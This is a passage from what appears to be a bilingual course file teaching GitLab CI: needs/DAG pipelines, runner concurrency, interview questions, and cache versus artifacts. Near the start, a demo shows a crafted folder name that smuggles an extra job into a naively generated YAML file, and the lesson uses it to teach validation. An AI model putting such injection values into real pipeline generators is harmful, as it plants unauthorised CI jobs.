  git('add', '-A'); git('commit', '-qm', 'them thu muc la');
  console.log('&#92;n--- cùng trình sinh, thư mục có tên lạ');
  console.log(&#96;cách ẩu, các job trong con.yml: &#36;{Object.keys(yaml.load(sinhAu(thuMucDoi()))).join(', ')}&#96;);
  try { sinhChat(thuMucDoi()); } catch (e) { console.log(&#96;cách chặt dừng lại — &#36;{e.message}&#96;); }
} finally {
  fs.rmSync(repo, { recursive: true, force: true });
}</code></pre>
<div class="out">thư mục đổi: api, web
--- con.yml (cách chặt)
test-api:
  script:
    - npm test --prefix api
test-web:
  script:
    - npm test --prefix web

--- cùng trình sinh, thư mục có tên lạ
cách ẩu, các job trong con.yml: test-1, len-may-that, .an
cách chặt dừng lại — tên thư mục lạ: "z&#92;nlen-may-that:&#92;n  script: [echo CHEN-VAO]&#92;n.an:&#92;n  x: 1"</div>
<p>Cách ẩu sinh ra job <code>len-may-that</code> mà không ai viết. Phòng bằng ba lớp: chỉ nhận tên đúng khuôn; để thư viện viết YAML (hoặc chọn từ danh sách cố định); và không cho pipeline của nhánh lạ chạm biến bí mật hay runner production (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">bài 8.4</a>). Người sửa được <code>.gitlab-ci.yml</code> của nhánh vốn đã viết được job trên nhánh đó. Nguy hiểm thật là khi trình sinh chạy ở chỗ quyền cao hơn người cung cấp dữ liệu.</p>

<h3>Đọc đồ thị pipeline</h3>
<p>Vào <strong>Build → Pipelines</strong>, bấm vào một pipeline. Ở trang chi tiết có mục <strong>Group jobs by</strong>:</p>
<ul>
<li><strong>Stage</strong>: các cột theo chặng.</li>
<li><strong>Job dependencies</strong>: nhóm theo quan hệ <code>needs</code>; bật thêm <strong>Show dependencies</strong> để thấy đường nối. Rê chuột lên một job thì các job nó phụ thuộc được làm nổi.</li>
<li>Pipeline hạ lưu hiện thành các thẻ ở bên phải đồ thị.</li>
<li>Đồ thị thu nhỏ (ở danh sách) luôn nhóm theo stage, đừng dùng nó để suy ra thứ tự thật.</li>
</ul>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Job đỏ đầu tiên</span><span class="lz-d">Tìm job đỏ sớm nhất, không phải job nằm cuối.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Lần xuống dưới</span><span class="lz-d">Job nào bị bỏ qua vì cần nó? Job nào vẫn chạy dù nó đỏ, và có nên thế không?</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Chuỗi dài nhất</span><span class="lz-d">Từ job xong muộn nhất, lần ngược theo job cha xong muộn nhất.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Chờ hay chạy?</span><span class="lz-d">Job nằm pending (chờ runner) lâu là thiếu chỗ chạy hoặc sai tag, không phải lỗi của needs.</span></div>
</div>
<p>Tài liệu GitLab cũng nói thẳng mặt trái: pipeline dùng <code>needs</code> có thể hiệu quả hơn, nhưng khó hiểu và khó phân tích hơn.</p>

<h3>Chạy thử từng bước 3: xem DAG trên GitLab của bạn</h3>
<p>Lưu tệp <code>thu-dag.gitlab-ci.yml</code> vào <code>jgc-lab/b71</code>. Job chỉ <code>sleep</code> (ngủ) vài chục giây để bạn kịp nhìn:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu]

default:
  image: node:22
  tags: [jgc-lab]

lint:      { stage: kiem,  script: [sleep 10] }
test-api:  { stage: kiem,  script: [sleep 20] }
test-web:  { stage: kiem,  script: [sleep 70] }
build-api: { stage: build, script: [sleep 60], needs: [lint, test-api] }
build-web: { stage: build, script: [sleep 30], needs: [lint, test-web] }
smoke-api: { stage: thu,   script: [sleep 20], needs: [build-api] }

chia-test:
  stage: kiem
  parallel: 3
  script:
    - echo "job $CI_NODE_INDEX/$CI_NODE_TOTAL"</code></pre>
<p>Muốn thấy job chạy song song, runner phải nhận được nhiều job cùng lúc. Số đó là <code>concurrent</code> trong <code>config.toml</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">bài 6.3</a>). Tệp này nằm trong volume của container runner, không nằm trong thư mục trên máy bạn, nên ta đọc và sửa nó bằng <code>docker compose exec</code>. Đặt 6 là đủ cho sáu job của chặng đầu (job chỉ ngủ nên nhẹ máy):</p>
<pre><code class="language-bash"># Chạy trong jgc-lab/lab. Xem giá trị cũ TRƯỚC và ghi lại.
docker compose exec runner grep '^concurrent' /etc/gitlab-runner/config.toml
# Đặt 6 để thử.
docker compose exec runner sed -i 's/^concurrent = .*/concurrent = 6/' /etc/gitlab-runner/config.toml</code></pre>
<p>Lệnh đầu in dòng đang có, ví dụ <code>concurrent = 1</code>. Ghi lại số đó. Lệnh sau thay cả dòng bằng <code>concurrent = 6</code>. Runner tự đọc lại tệp, không cần khởi động lại. Rồi sang <code>jgc-lab/labflow</code> đẩy một nhánh thử:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Chạy trong jgc-lab/labflow, sau khi đã chép thu-dag.gitlab-ci.yml vào jgc-lab/b71.
set -euo pipefail
git switch -c thu-7-1
cp ../b71/thu-dag.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml
git commit -m "ci: thu DAG voi needs"
git push -u origin thu-7-1</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> trong chế độ Job dependencies, <code>build-api</code> chuyển sang chạy trong khi <code>test-web</code> vẫn còn chạy; <code>chia-test</code> hiện thành ba job <code>1/3</code>, <code>2/3</code>, <code>3/3</code>, log mỗi job in đúng số của nó. Nếu mọi job chạy lần lượt, kiểm <code>concurrent</code>. <strong>Đạt khi:</strong> giờ bắt đầu của <code>build-api</code> sớm hơn giờ kết thúc của <code>test-web</code>. Xong thì <code>git switch -</code> để về nhánh cũ.</p></div>
<p>Khi pipeline thử đã chạy xong, trả <code>concurrent</code> về như cũ. Để 6 thì những lần sau máy bạn có thể phải gánh sáu job nặng cùng lúc.</p>
<pre><code class="language-bash"># Thử xong, chạy trong jgc-lab/lab. Thay số 1 bằng giá trị cũ bạn đã ghi.
docker compose exec runner sed -i 's/^concurrent = .*/concurrent = 1/' /etc/gitlab-runner/config.toml</code></pre>

<h3>cuongthai.com: khi nào chưa cần</h3>
<div class="note-ct"><p>cuongthai.com hiện deploy bằng một script chạy tay theo trình tự cố định, còn GitHub Actions lo phần kiểm lint và typecheck. Với một người và một VPS, hai ba bước kiểm chạy song song là đủ. DAG nhiều tầng đáng dùng khi có nhiều phần build độc lập, nhiều người push trong ngày và có máy rảnh để chạy song song. Còn pipeline cha–con đáng dùng khi một tệp CI đã khó đọc và các phần có chủ khác nhau.</p></div>
<p>Một điều <code>needs</code> <em>không</em> làm được: nó chỉ xếp thứ tự <em>trong một</em> pipeline. Ngày 03/07 và 06/07/2026, cuongthai.com từng bị hai quy trình deploy đua nhau. Hai pipeline đua nhau thì DAG đẹp mấy cũng vậy; cần khoá "mỗi lúc một deploy" (<code>resource_group</code>, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>.gitlab-ci.yml</code> được review như mã. Thay đổi <code>needs</code> của job deploy phải có người hiểu pipeline duyệt.</li>
<li>Đo trước khi tối ưu: ghi thời lượng từng job, tìm chuỗi dài nhất, sửa mắt xích đó.</li>
<li>Đặt tên job nói rõ việc và phần (<code>test-api</code>, không phải <code>job2</code>).</li>
<li>Monorepo: mỗi đội sở hữu tệp con của mình; tệp cha mỏng. Dùng lại cấu hình bằng <code>include</code> và template ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>.</li>
<li>Việc hay giao cho intern: "tách bộ test thành 3 phần", "thêm job quét vào đồ thị mà deploy vẫn phải chờ nó", "pipeline báo job cần không tồn tại, sửa đi".</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1 (intern). "stages khác needs thế nào?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> stages xếp job thành chặng, chặng sau chờ cả chặng trước. needs cho job chạy ngay khi các job nó kể tên xong, tạo thành DAG.</li>
<li><em>Đào sâu:</em> "Vì sao có needs mà pipeline không nhanh hơn?" Có thể chỉ có một chỗ chạy, hoặc job được rút ngắn không nằm trên đường tới hạn.</li>
<li><em>Lỗi hay gặp:</em> nói "needs làm job chạy nhanh hơn". Nó chỉ làm job bắt đầu sớm hơn.</li>
</ul>
<p><strong>2 (intern/fresher). "parallel: 5 có làm test nhanh gấp 5 không?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> Không tự động. Phải chia test theo <code>CI_NODE_INDEX</code>/<code>CI_NODE_TOTAL</code>, và còn tốn thời gian khởi động mỗi job.</li>
<li><em>Đào sâu:</em> "Chia xong sao test lại đỏ chập chờn?" Các phần dùng chung dữ liệu hay cổng, hoặc test ngầm dựa vào thứ tự chạy.</li>
<li><em>Lỗi hay gặp:</em> không biết rằng năm job đang chạy cùng một bộ test.</li>
</ul>
<p><strong>3 (1–2 năm). "Trigger pipeline con rồi, vì sao con đỏ mà cha vẫn xanh?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> Job trigger không có <code>strategy</code> thì thành công ngay khi tạo được con. Thêm <code>strategy: mirror</code>.</li>
<li><em>Đào sâu:</em> "Khi nào cố ý không dùng mirror?" Khi việc bên dưới chỉ là thông báo hay việc phụ không được chặn phát hành, và đội chấp nhận rủi ro đó.</li>
<li><em>Lỗi hay gặp:</em> đổ cho <code>allow_failure</code> mà chưa kiểm <code>strategy</code>.</li>
</ul>
<p><strong>4 (3+ năm). "Repo 12 dịch vụ, pipeline 40 phút. Bạn làm gì?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> Đo từng job và thời gian chờ runner; tách theo thay đổi; DAG cho các làn độc lập; cha–con theo dịch vụ; cache và artifact đúng chỗ; thêm sức chạy nếu nút cổ chai là hàng đợi.</li>
<li><em>Đào sâu:</em> "Rủi ro khi chỉ chạy dịch vụ có thay đổi?" Thư viện dùng chung đổi mà dịch vụ phụ thuộc không được test.</li>
<li><em>Lỗi hay gặp:</em> nhảy vào thêm máy trước khi đo.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab/b71</code>, chạy <code>node 01-lich.mjs</code>. Rồi sửa <code>test-web</code> trong <code>phut.json</code> thành 3, đoán đường tới hạn mới và tổng phút <em>trước</em> khi chạy lại. Xong trả về 7.</li>
<li>Thêm vào <code>dag.gitlab-ci.yml</code> job <code>quet-bi-mat</code> ở stage <code>kiem</code>, thêm <code>"quet-bi-mat": 5</code> vào <code>phut.json</code>. Sửa <code>needs</code> sao cho <code>deploy-thu</code> không thể chạy khi quét hỏng. Kiểm bằng <code>02-hong.mjs</code>: đổi <code>hong: ['e2e-web']</code> thành <code>hong: ['quet-bi-mat']</code> (hai dòng in <code>e2e-web</code> cũng đổi tên theo) và đọc khối B.</li>
<li>Chạy <code>node 04-chia-test.mjs</code>, thêm một tệp test thứ sáu vào <code>chia/test</code> rồi chạy lại.</li>
<li>Đẩy <code>thu-dag.gitlab-ci.yml</code> lên nhánh thử và mở chế độ Job dependencies (đặt <code>concurrent</code> như ở "Chạy thử từng bước 3", xong thì trả lại giá trị cũ).</li>
</ol><p><strong>Đạt khi:</strong> bước 1 bạn đoán đúng cả đường và số; bước 2 khối B in <code>deploy-thu: KHÔNG chạy</code>; bước 3 dòng "gộp lại" bằng tổng số ca và <code>trùng nhau: 0</code>; bước 4 thấy ba job <code>chia-test</code> và <code>build-api</code> bắt đầu trước khi <code>test-web</code> xong.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">needs (cần)</span><span class="v">Khoá kể tên những job phải xong trước; job bắt đầu ngay khi chúng xong.</span></div>
<div class="kv"><span class="k">DAG (đồ thị có hướng không vòng)</span><span class="v">Bản vẽ ai chờ ai, mũi tên một chiều, không quay vòng.</span></div>
<div class="kv"><span class="k">Critical path (đường tới hạn)</span><span class="v">Chuỗi phụ thuộc dài nhất, quyết định tổng thời gian khi đủ máy.</span></div>
<div class="kv"><span class="k">parallel:matrix (ma trận song song)</span><span class="v">Một định nghĩa job nở thành nhiều job, mỗi job một bộ biến.</span></div>
<div class="kv"><span class="k">Sharding (chia phần)</span><span class="v">Cắt bộ test thành nhiều phần không trùng để chạy song song.</span></div>
<div class="kv"><span class="k">Parent-child (pipeline cha–con)</span><span class="v">Pipeline gọi pipeline khác trong cùng project.</span></div>
<div class="kv"><span class="k">Downstream (hạ lưu)</span><span class="v">Pipeline được một pipeline khác kích hoạt.</span></div>
<div class="kv"><span class="k">strategy: mirror (soi trạng thái)</span><span class="v">Job trigger mang đúng trạng thái của pipeline hạ lưu.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Mặc định GitLab chờ theo stage; <code>needs</code> cho job đi ngay khi thứ nó cần đã xong.</li>
<li>Job deploy chỉ được bảo vệ bởi những mũi tên đi vào nó, nên đừng xoá tên phép kiểm cho nhanh.</li>
<li>DAG chỉ rút giờ khi có chỗ chạy rảnh, và chỉ chuỗi dài nhất quyết định tổng.</li>
<li><code>parallel</code> chỉ nhân job; chia việc là phần của bạn, và <code>needs</code> vào tên gốc nghĩa là chờ mọi bản.</li>
<li>Job trigger không khai <code>strategy</code> sẽ xanh ngay khi pipeline dưới được tạo; dùng <code>strategy: mirror</code>.</li>
<li>Trình sinh YAML phải coi dữ liệu lấy từ repo là không đáng tin.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/yaml/needs/" target="_blank" rel="noopener">
  <span class="lc-ico">🕸️</span>
  <span class="lc-body"><span class="lc-title">GitLab — needs</span><span class="lc-sub">Cách dựng pipeline theo phụ thuộc và lỗi "job không tồn tại trong pipeline".</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">🦊</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax</span><span class="lc-sub">Tra needs, parallel, parallel:matrix, trigger, strategy.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/matrix_expressions/" target="_blank" rel="noopener">
  <span class="lc-ico">🔢</span>
  <span class="lc-body"><span class="lc-title">GitLab — Matrix expressions</span><span class="lc-sub">Cú pháp nối job ma trận 1 với 1 và các giới hạn.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/downstream_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🧬</span>
  <span class="lc-body"><span class="lc-title">GitLab — Downstream pipelines</span><span class="lc-sub">Cha–con, đa dự án, cấu hình sinh động, truyền artifact.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Node.js — Test runner</span><span class="lc-sub">Cờ --test-shard để chia bộ test.</span></span>
</a>
</div>
`,
    },
    {
      title: "7.2 — cache vs artifacts, and why builds are slow|||7.2 — cache vs artifacts, và vì sao build chậm",
      slug: "jgc-7-2-cache-artifacts",
      type: "LESSON",
      isFreePreview: true,
      description: "Phân biệt cache và artifacts trong GitLab CI: cache theo lockfile, artifact có hạn, báo cáo test JUnit và cách đo thời gian từng job để biết build chậm ở đâu.",
      content: `${SL('jgc-07-2')}
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Lesson 7.2 · cache, artifacts, build time</span>
<h2>Cache saves you from redoing work, artifacts give the next job something to use — mix them up and the build is both slow and wrong</h2>
<p class="lead">This lesson answers: in GitLab CI, which files belong in <code>cache</code> and which in <code>artifacts</code> (saved output files), and how do you find where a build is slow. By the end you can write a cache keyed on the lockfile, artifacts with an expiry, a test report shown in the interface, and measure the time of every job.</p>

<p>A first-week internship scene: your mentor says "every job downloads the libraries again, please add a cache". You add a few lines and the pipeline turns green. A week later the deploy job reports a missing <code>dist</code> folder, because you put the build output in the cache. This lesson keeps you out of that situation.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-5-1-cache-mua-gi">GitHub Actions 5.1</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-5-2-khoa-cache">5.2 — cache keys</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-5-4-artifact">5.4 — artifacts</a>: a cache is only for speed, the cache key decides when you get a hit, and an artifact is output you must keep. GitLab differs in three places: the cache lives <em>on the runner machine</em> (the machine running the job) by default, jobs in later stages <em>download</em> artifacts without you writing a line, and test reports are a built-in key in the YAML (configuration file).</p></div>

<p>You need: the <code>jgc-lab</code> folder (with <code>js-yaml</code> installed), the <code>labflow</code> project and the runner tagged <code>jgc-lab</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>; how to write a job (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>) and <code>needs</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>); Node 22 or later. Create the folder <code>jgc-lab/b72</code> for this lesson's files.</p>

<h3>Picture it: a shared cupboard and a crate for the next shift</h3>
<p>A <strong>cache</strong> is a shared tool cupboard in a workshop. Whoever needs a spanner takes it from there instead of going to the shop. An empty cupboard is fine: you buy again, you only lose time.</p>
<p>An <strong>artifact</strong> is a crate the morning shift packs for the afternoon shift. It has a slip saying who packed it, when, and how long to keep it. Lose the crate and the afternoon shift cannot work.</p>
<p>One question to check yourself: <em>"If I delete this completely, does the pipeline only get slower, or does it break?"</em> Only slower: cache. Broken: artifact.</p>
<table>
<thead><tr><th>Question</th><th><code>cache</code></th><th><code>artifacts</code></th></tr></thead>
<tbody>
<tr><td>Used for</td><td>Libraries downloaded from the internet</td><td>Build output, reports, files to view or download later</td></tr>
<tr><td>Where it lives</td><td>On the runner machine; in S3 storage if distributed cache (a cache shared between runners) is enabled</td><td>On the GitLab server, downloadable</td></tr>
<tr><td>Is it sure to be there</td><td><strong>Not guaranteed</strong></td><td>Until it expires or is deleted</td></tr>
<tr><td>How a later job gets it</td><td>Any job declaring the same key tries to fetch it</td><td>By default all artifacts of earlier stages are downloaded; a job with <code>needs</code> downloads only those of the jobs listed in <code>needs</code></td></tr>
<tr><td>Across pipelines</td><td>Yes, that is the main purpose</td><td>By default travels within one pipeline</td></tr>
</tbody>
</table>
<p>Remember <code>needs</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>: a job with <code>needs</code> downloads artifacts only from the jobs listed in <code>needs</code>, not from all earlier stages; with <code>needs: []</code> it downloads nothing.</p>
<p>The GitLab documentation says it plainly: caching is an optimisation and is not guaranteed to always work, so a job must be able to regenerate the files when the cache is empty.</p>

<h3>The path of one job: what arrives first</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">wait for a runner, pull the image, fetch code</span><span class="lz-d">None of your script has run yet, but time is already spent.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">restore the cache</span><span class="lz-d">Look up the key, unpack into the project folder.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">download artifacts</span><span class="lz-d">Comes AFTER the cache. On the same path, the artifact overwrites the cache.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">before_script, script, after_script</span><span class="lz-d">Your part of the work.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">save the cache, upload artifacts</span><span class="lz-d">Files created in after_script count too.</span></div>
</div>
<p>Consequence of step 3: do not put the same path in both <code>cache</code> and <code>artifacts</code>. You will not know which copy you are reading.</p>

<h3>Why builds are slow: split the time before fixing it</h3>
<p>"The build is slow" is like "getting to class takes too long". Waiting for the bus, stuck in traffic, or the walk from the gate to the room? Each cause has a different fix.</p>
<table>
<thead><tr><th>Where time goes</th><th>Sign</th><th>Does a cache help</th><th>Direction of the fix</th></tr></thead>
<tbody>
<tr><td>Waiting for a runner</td><td>Job sits in <code>pending</code></td><td>No</td><td>Add runners or raise <code>concurrent</code> (jobs running at once), drop useless jobs</td></tr>
<tr><td>Pulling the image</td><td>Log stalls while downloading the image</td><td>No</td><td>Smaller image, runner keeps images</td></tr>
<tr><td>Installing libraries</td><td><code>npm ci</code> is long in every job</td><td>Yes</td><td>Cache npm's download folder</td></tr>
<tr><td>Test, build</td><td>The <code>script</code> part takes most of it</td><td>Little</td><td>Split tests, DAG (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>)</td></tr>
<tr><td>Packing and uploading</td><td>The end of the log drags on</td><td>It can make it worse</td><td>Narrow the <code>paths</code> of cache and artifacts</td></tr>
</tbody>
</table>
<p>Note the last row: a cache must also be compressed, downloaded, unpacked and uploaded. Caching a big folder that is rarely useful makes the job slower than no cache. Only measuring tells you.</p>

<h3>This lesson's CI file: LabFlow with cache, artifacts and a test report</h3>
<p>Save as <code>jgc-lab/b72/labflow.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">stages: [test, build, smoke]

default:
  image: node:22
  tags: [jgc-lab]
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    paths: [.npm/]
    policy: pull
  before_script:
    - npm ci --cache .npm --prefer-offline

test:
  stage: test
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    paths: [.npm/]
    policy: pull-push
  script:
    - mkdir -p bao-cao
    - node --test --test-reporter=spec --test-reporter-destination=stdout --test-reporter=junit --test-reporter-destination=bao-cao/junit.xml
  artifacts:
    when: always
    paths: [bao-cao/]
    reports:
      junit: bao-cao/junit.xml
    expire_in: 1 week

build:
  stage: build
  script:
    - mkdir -p dist/ci
    - cp -r src package.json package-lock.json dist/
    - cp ci/smoke.sh dist/ci/
  artifacts:
    paths: [dist/]
    expire_in: 1 day

smoke:
  stage: smoke
  dependencies: [build]
  cache: []
  before_script: []
  script:
    - bash dist/ci/smoke.sh</code></pre>
<p>Read it from the top:</p>
<ul>
<li><code>default.cache</code>: every job uses a cache keyed on <code>package-lock.json</code> (the file recording the exact version of each library), the folder <code>.npm/</code>, and <code>policy: pull</code> (read only).</li>
<li><code>test</code> is the only job allowed to write the cache (<code>pull-push</code>). A <code>cache</code> in a job <em>replaces the whole block</em> from <code>default</code>, so key and paths must be written again.</li>
<li><code>test</code> writes a JUnit report (an XML format for test results that many tools read) and keeps it one week.</li>
<li><code>build</code> packs the folder <code>dist/</code> as an artifact, kept one day.</li>
<li><code>smoke</code> takes only <code>build</code>'s artifact (<code>dependencies</code>), turns the cache off with <code>cache: []</code> and skips <code>npm ci</code>.</li>
</ul>
<p>The authoring machine has no GitLab, but the commands in the file were really run on clean copies of LabFlow, with artifacts copied by hand between jobs (output labels are in Vietnamese: "mã thoát" means exit code):</p>
<div class="out">job test: mã thoát 0
  ℹ tests 2
  ℹ pass 2
  ℹ fail 0
  bao-cao/junit.xml có: true
job build: mã thoát 0
job smoke: mã thoát 0
  200 /health
  200 /api/phong
  200 /api/trung?phong=A1&amp;tu=8&amp;den=10
  SMOKE OK</div>

<h3>A cache keyed on the lockfile</h3>
<p>A <strong>cache key</strong> is the label on a cupboard drawer. Same label, same drawer. The hard question is when to change the label. A good answer for Node: when the list of libraries changes, which means when the lockfile changes.</p>
<div class="kv-grid">
<div class="kv"><span class="k">cache:key:files</span><span class="v">The key is a hash (SHA, a fingerprint) computed from the CONTENT of the listed files. Up to 10 files.</span></div>
<div class="kv"><span class="k">cache:key:prefix</span><span class="v">Text put before the hash, such as <code>npm</code>, to tell kinds of cache apart.</span></div>
<div class="kv"><span class="k">None of the files exist</span><span class="v">The key falls back to <code>default</code> (with a prefix, <code>npm-default</code>).</span></div>
<div class="kv"><span class="k">cache:paths</span><span class="v">Paths inside the project folder. They cannot point outside.</span></div>
</div>
<p>Because they cannot point outside, you cannot cache <code>~/.npm</code> (where npm stores downloads by default). The way the GitLab documentation suggests: tell npm to use <code>.npm/</code> inside the project with <code>npm ci --cache .npm --prefer-offline</code> (use what is already there, download only what is missing).</p>
<p>This program simulates how the key changes over five commits. Save <code>01-khoa.mjs</code> next to the CI file:</p>
<pre><code class="language-javascript">// SIMULATION: when does the cache key change. Run: node 01-khoa.mjs
import fs from 'node:fs';
import crypto from 'node:crypto';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (cache:key:files, prefix)');
const ci = yaml.load(fs.readFileSync(new URL('./labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const { files, prefix } = ci.default.cache.key;

// The key comes from the CONTENT of the listed files. Missing files are ignored; none at all gives "default".
// The hash here is sha256, our choice: the real string GitLab generates differs.
function khoa(repo) {
  const co = files.filter((t) =&gt; t in repo);
  if (co.length === 0) return &#96;&#36;{prefix}-default&#96;;
  const bam = crypto.createHash('sha256');
  for (const t of co) bam.update(repo[t]);
  return &#96;&#36;{prefix}-&#36;{bam.digest('hex').slice(0, 12)}&#96;;
}

const v1 = { 'package-lock.json': 'ms@2.1.3', 'src/server.mjs': 'bản 1' };
const cacCommit = [
  ['c1  commit đầu', v1],
  ['c2  chỉ sửa src/', { ...v1, 'src/server.mjs': 'bản 2' }],
  ['c3  thêm một gói (lockfile đổi)', { ...v1, 'package-lock.json': 'ms@2.1.3 + zod' }],
  ['c4  gỡ gói đó (lockfile như cũ)', v1],
  ['c5  quên commit lockfile', { 'src/server.mjs': 'bản 1' }],
];

const daCo = new Set();
for (const [ten, repo] of cacCommit) {
  const k = khoa(repo);
  console.log(&#96;&#36;{ten.padEnd(34)} &#36;{k.padEnd(18)} &#36;{daCo.has(k) ? 'TRÚNG' : 'TRƯỢT'}&#96;);
  daCo.add(k);
}

console.log('&#92;nNếu viết key: $CI_COMMIT_REF_SLUG (theo nhánh) thay vì theo tệp:');
for (const nhanh of ['main', 'feature-dat-phong', 'fix-gio'])
  console.log(&#96;  nhánh &#36;{nhanh.padEnd(18)} -&gt; khoá "&#36;{nhanh}" (đổi lockfile KHÔNG đổi khoá)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (cache:key:files, prefix)
c1  commit đầu                     npm-2083576c5af8   TRƯỢT
c2  chỉ sửa src/                   npm-2083576c5af8   TRÚNG
c3  thêm một gói (lockfile đổi)    npm-ee39de828e9f   TRƯỢT
c4  gỡ gói đó (lockfile như cũ)    npm-2083576c5af8   TRÚNG
c5  quên commit lockfile           npm-default        TRƯỢT

Nếu viết key: $CI_COMMIT_REF_SLUG (theo nhánh) thay vì theo tệp:
  nhánh main               -&gt; khoá "main" (đổi lockfile KHÔNG đổi khoá)
  nhánh feature-dat-phong  -&gt; khoá "feature-dat-phong" (đổi lockfile KHÔNG đổi khoá)
  nhánh fix-gio            -&gt; khoá "fix-gio" (đổi lockfile KHÔNG đổi khoá)</div>
<p>In the output, TRÚNG means hit and TRƯỢT means miss. The simulation keeps these rules: key from file content, missing files give <code>default</code>. It <strong>leaves out</strong> GitLab's real hashing and the <code>-protected</code>/<code>-non_protected</code> suffix (below). Read line c4: remove the package, the lockfile returns to its old content, and the old cache hits again.</p>
<p><strong>What if</strong> you forget to commit the lockfile (c5)? The key becomes <code>npm-default</code>, and <code>npm ci</code> also refuses to run without a lockfile.</p>

<h3>Step-by-step run 1: what caching .npm really saves</h3>
<p>This runs the real <code>npm</code>. To need no network it starts a fake <strong>registry</strong> (package store) on <code>127.0.0.1:20400</code> with a few home-made packages, and counts how many compressed files (tarballs) npm has to download. Save <code>03-npm-cache.mjs</code>:</p>
<pre><code class="language-javascript">// REAL npm ci against a fake registry on 127.0.0.1 (3–4 home-made packages). Run: node 03-npm-cache.mjs
// Every request is delayed 300 ms (our own number, standing in for a distant network).
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { execFile, execFileSync } from 'node:child_process';
import { promisify } from 'node:util';

const CONG = 20400;
const REG = &#96;http://127.0.0.1:&#36;{CONG}/&#96;;
const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-reg-'));
const env = {
  ...process.env, npm_config_registry: REG, npm_config_audit: 'false', npm_config_fund: 'false',
  npm_config_update_notifier: 'false', npm_config_userconfig: path.join(goc, 'trong-1'),
  npm_config_globalconfig: path.join(goc, 'trong-2'), npm_config_cache: path.join(goc, 'cache-dong-goi'),
};

// 1) build 4 real packages with npm pack
const goi = new Map();
for (const ten of ['lf-lich', 'lf-phong', 'lf-thiet-bi', 'lf-iot']) {
  const d = path.join(goc, 'nguon', ten);
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify({ name: ten, version: '1.0.0' }));
  fs.writeFileSync(path.join(d, 'index.js'), &#96;module.exports = '&#36;{ten}';&#92;n&#96;);
  const tep = execFileSync('npm', ['pack', '--silent'], { cwd: d, env, encoding: 'utf8' }).trim();
  const du = fs.readFileSync(path.join(d, tep));
  goi.set(ten, { du, integrity: &#96;sha512-&#36;{crypto.createHash('sha512').update(du).digest('base64')}&#96; });
}

// 2) fake registry: count the requests
let dem = { meta: 0, tgz: 0 };
const server = http.createServer((req, res) =&gt; {
  setTimeout(() =&gt; {
    const [ten, , tep] = req.url.slice(1).split('/');
    const g = goi.get(ten);
